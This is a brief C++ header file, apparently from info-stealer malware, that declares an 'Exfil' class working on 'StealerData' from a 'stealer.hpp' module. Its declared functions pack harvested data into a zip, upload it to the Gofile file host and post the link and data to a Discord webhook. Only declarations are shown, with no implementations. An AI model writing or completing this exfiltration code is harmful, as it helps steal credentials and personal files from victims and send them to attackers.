#pragma once
#include "common.hpp"
#include "stealer.hpp"

class Exfil {
public:
    static bool create_zip(const std::wstring& zip_path, const StealerData& data);
    static std::wstring upload_gofile(const std::wstring& zip_path);
    static bool send_discord_webhook(const std::wstring& webhook_url,
                                      const std::wstring& gofile_url,
                                      const std::wstring& zip_path,
                                      const StealerData& data);
};
